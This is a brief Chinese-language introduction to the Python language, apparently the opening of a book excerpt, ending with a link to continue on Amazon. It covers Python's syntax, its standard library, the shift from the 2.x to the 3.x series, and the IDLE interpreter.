Python 是一种用于交互式、可移植且灵活程序的编程语言。它具有易于与其他系统对接的语法。它是面向对象的，意味着它关注面向对象的数据、模块和类。您可以将其用于通用编程。它还拥有广泛的标准库，可让您更快速、更可靠地工作。

Python 的早期版本是 2x 系列，即使在 3x 系列出现后，它仍然非常有用，因为其功能与更多应用程序和系统兼容。由于某些更新，Python 3 系列仍未被其他设备接受。有些系统尚未适配 Python 3。

尽管如此，Python 3 仍是 Python 编程语言的最新系列。与 Python 2 一样，它比大多数编程语言更容易学习，因为其语法清晰简单，不难掌握，不像静态类型语言那样。

Python 还拥有交互式解释器，例如 IDLE，可让学习者快速编写代码并即时检查语法是否正确。

在本书中，我们将专注于 Python 3 系列。

单击此处在 Amazon 上查看其余内容。

